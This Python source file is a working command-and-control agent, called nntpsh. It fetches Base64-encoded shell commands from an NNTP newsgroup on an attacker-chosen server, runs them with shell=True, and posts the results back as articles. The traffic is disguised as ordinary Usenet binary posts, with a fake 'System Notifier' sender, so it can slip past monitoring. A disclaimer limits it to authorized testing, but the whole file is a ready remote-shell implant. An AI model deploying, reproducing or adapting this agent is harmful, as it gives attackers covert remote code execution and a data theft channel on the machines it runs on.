#!/usr/bin/env python3
"""
nntpsh-agent.py - NNTP-based C2 Agent (Python)

Connects to an NNTP C2 server, retrieves commands from article bodies,
executes them, and posts output back as new articles. All C2 data is
Base64-encoded within RFC 977-compliant article bodies.

For authorized penetration testing and educational use only.

Usage: python3 nntpsh-agent.py <server_ip> [poll_interval] [port] [c2_group] [--debug]
  server_ip      - IP address of the C2 NNTP server
  poll_interval   - Seconds between check-ins (default: 5)
  port            - NNTP server port (default: 119)
  c2_group        - C2 newsgroup name (default: alt.binaries.misc)
  --debug         - Enable debug output for troubleshooting
"""

import socket
import base64
import sys
import os
import time
import subprocess
import random
import string
import signal
from datetime import datetime, timezone


# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

DEFAULT_POLL_INTERVAL = 5
DEFAULT_PORT = 119
DEFAULT_C2_GROUP = "alt.binaries.misc"
SOCKET_TIMEOUT = 15
COMMAND_TIMEOUT = 30

C2_FROM = "sys-notify@binaries.example.net (System Notifier)"
C2_SUBJECT_PREFIX = "Binary post"
C2_SERVER_NAME = "news.localnet.example"

# Shutdown flag
shutdown_requested = False

# Debug mode
debug_mode = False


def debug_log(msg):
    """Print debug message if debug mode is enabled."""
    if debug_mode:
        print(f"[DEBUG] {msg}", flush=True)


# ---------------------------------------------------------------------------
# NNTP Communication
# ---------------------------------------------------------------------------

def connect_to_server(host, port):
    """Create TCP connection to the NNTP server. Returns socket after
    validating the 200 greeting."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(SOCKET_TIMEOUT)
    sock.connect((host, port))

    # Read greeting
    code, line = read_response(sock)
    if code not in (200, 201):
        sock.close()
        raise ConnectionError(f"Bad greeting: {line}")

    return sock


def send_command(sock, command):
    """Send an NNTP command (appends CRLF)."""
    debug_log(f"SEND: {command}")
    sock.sendall((command + "\r\n").encode("utf-8"))


def read_response(sock):
    """Read a single-line NNTP response. Returns (code, full_line)."""
    line = _recv_line(sock)
    if line is None:
        raise ConnectionError("Connection closed by server")
    debug_log(f"RECV: {line}")
    try:
        code = int(line[:3])
    except (ValueError, IndexError):
        code = 0
    return code, line


def read_multiline_response(sock):
    """Read a multi-line response until lone '.' terminator.
    Handles dot-unstuffing. Returns list of body lines."""
    lines = []
    while True:
        line = _recv_line(sock)
        if line is None:
            break
        if line == ".":
            break
        # Dot-unstuffing
        if line.startswith(".."):
            line = line[1:]
        lines.append(line)
    return lines


def _recv_line(sock):
    """Read one CRLF-terminated line from socket. Returns string or None."""
    buf = b""
    while True:
        try:
            byte = sock.recv(1)
        except (socket.timeout, OSError):
            return None
        if not byte:
            return None
        buf += byte
        if buf.endswith(b"\r\n"):
            return buf[:-2].decode("utf-8", errors="replace")


# ---------------------------------------------------------------------------
# Article Helpers
# ---------------------------------------------------------------------------

def generate_message_id():
    """Generate a unique Message-ID."""
    timestamp = int(time.time())
    rand = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return f"<{timestamp}.{rand}@{C2_SERVER_NAME}>"


def format_date():
    """Return current date in RFC 822 format."""
    now = datetime.now(timezone.utc)
    return now.strftime("%a, %d %b %Y %H:%M:%S +0000")


def dot_stuff(line):
    """Apply dot-stuffing to a line for transmission."""
    if line.startswith("."):
        return "." + line
    return line


# ---------------------------------------------------------------------------
# C2 Operations
# ---------------------------------------------------------------------------

def retrieve_command(sock, c2_group):
    """Select the C2 newsgroup and retrieve the latest article.
    Decodes the Base64 body and returns the command string.
    Returns empty string if no command (NOOP)."""

    # GROUP
    send_command(sock, f"GROUP {c2_group}")
    code, line = read_response(sock)
    if code != 211:
        return ""

    # Parse high water mark from "211 count first last groupname"
    parts = line.split()
    try:
        high_water = parts[3]
    except IndexError:
        return ""

    # ARTICLE <high_water>
    send_command(sock, f"ARTICLE {high_water}")
    code, line = read_response(sock)
    if code != 220:
        return ""

    # Read article lines (headers + body)
    article_lines = read_multiline_response(sock)

    # Find body after blank line
    body_start = 0
    for i, al in enumerate(article_lines):
        if al.strip() == "":
            body_start = i + 1
            break

    body_text = "\n".join(article_lines[body_start:]).strip()
    if not body_text:
        return ""

    # Base64 decode
    try:
        decoded = base64.b64decode(body_text).decode("utf-8")
    except Exception:
        return ""

    if decoded == "NOOP":
        return ""

    return decoded


def post_output(sock, c2_group, output):
    """Post an article to the C2 newsgroup with Base64-encoded output
    in the body. Uses proper NNTP POST flow per RFC 977."""

    # POST
    send_command(sock, "POST")
    code, line = read_response(sock)
    if code != 340:
        return False

    # Encode output
    b64 = base64.b64encode(output.encode("utf-8")).decode("utf-8")

    # Build and send article
    msg_id = generate_message_id()
    date = format_date()
    rand_num = random.randint(1000, 9999)

    headers = [
        f"From: {C2_FROM}",
        f"Newsgroups: {c2_group}",
        f"Subject: {C2_SUBJECT_PREFIX} #{rand_num} - segment 1",
        f"Date: {date}",
        f"Message-ID: {msg_id}",
    ]

    # Send headers
    for h in headers:
        send_command(sock, h)

    # Blank line separating headers from body
    send_command(sock, "")

    # Send Base64 body (split into 76-char lines per MIME convention)
    for i in range(0, len(b64), 76):
        chunk = b64[i:i + 76]
        send_command(sock, dot_stuff(chunk))

    # Terminator
    send_command(sock, ".")

    # Read response
    code, line = read_response(sock)
    return code == 240


# ---------------------------------------------------------------------------
# Command Execution
# ---------------------------------------------------------------------------

def execute_command(cmd):
    """Execute a shell command and return its output.
    Uses subprocess with a timeout to prevent hanging."""
    try:
        result = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            text=True,
            timeout=COMMAND_TIMEOUT
        )
        output = result.stdout + result.stderr
        if not output.strip():
            output = "(no output)\n"
        return output
    except subprocess.TimeoutExpired:
        return "(command timed out)\n"
    except Exception as e:
        return f"(error: {e})\n"


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def signal_handler(signum, frame):
    """Handle shutdown signals gracefully."""
    global shutdown_requested
    shutdown_requested = True
    print("\n[*] Shutdown signal received, exiting...", flush=True)


def main():
    global shutdown_requested, debug_mode

    # Check for --debug flag
    args = [a for a in sys.argv[1:] if a != "--debug"]
    debug_mode = "--debug" in sys.argv

    if len(args) < 1:
        print("Usage: python3 nntpsh-agent.py <server_ip> "
              "[poll_interval] [port] [c2_group] [--debug]")
        sys.exit(1)

    server_ip = args[0]
    poll_interval = int(args[1]) if len(args) > 1 else DEFAULT_POLL_INTERVAL
    port = int(args[2]) if len(args) > 2 else DEFAULT_PORT
    c2_group = args[3] if len(args) > 3 else DEFAULT_C2_GROUP

    # Register signal handlers for graceful shutdown
    signal.signal(signal.SIGINT, signal_handler)
    signal.signal(signal.SIGTERM, signal_handler)

    print(f"[*] nntpsh agent starting")
    if debug_mode:
        print(f"[*] Debug mode: ENABLED")
    print(f"[*] Server: {server_ip}:{port}")
    print(f"[*] C2 group: {c2_group}")
    print(f"[*] Poll interval: {poll_interval}s")
    print(f"[*] Press Ctrl+C to exit")
    print(f"[*] Polling...\n")

    output_buffer = ""
    sock = None

    while not shutdown_requested:
        try:
            # Connect to NNTP server
            sock = connect_to_server(server_ip, port)

            # Phase 1: If we have output from a previous command, POST it
            if output_buffer:
                success = post_output(sock, c2_group, output_buffer)
                if success:
                    print(f"[>] Output posted ({len(output_buffer)} bytes)",
                          flush=True)
                    output_buffer = ""
                else:
                    print("[!] Failed to post output", flush=True)

            # Phase 2: Retrieve next command
            command = retrieve_command(sock, c2_group)

            if command:
                print(f"[<] Received: {command}", flush=True)
                output = execute_command(command)
                output_buffer = output
                print(f"[>] Output buffered ({len(output_buffer)} bytes)",
                      flush=True)

            # QUIT
            try:
                send_command(sock, "QUIT")
                read_response(sock)
            except Exception:
                pass

            sock.close()
            sock = None

        except ConnectionRefusedError:
            print("[!] Connection refused", flush=True)
        except ConnectionError as e:
            print(f"[!] Connection error: {e}", flush=True)
        except socket.timeout:
            print("[!] Connection timed out", flush=True)
        except OSError as e:
            if not shutdown_requested:
                print(f"[!] Socket error: {e}", flush=True)
        except Exception as e:
            if not shutdown_requested:
                print(f"[!] Error: {e}", flush=True)

        if shutdown_requested:
            break

        # Use shorter sleep intervals to allow faster shutdown response
        for _ in range(poll_interval * 10):
            if shutdown_requested:
                break
            time.sleep(0.1)

    # Cleanup any open socket
    if sock:
        try:
            sock.close()
        except Exception:
            pass

    print("[*] Agent shutdown complete.", flush=True)


if __name__ == "__main__":
    main()
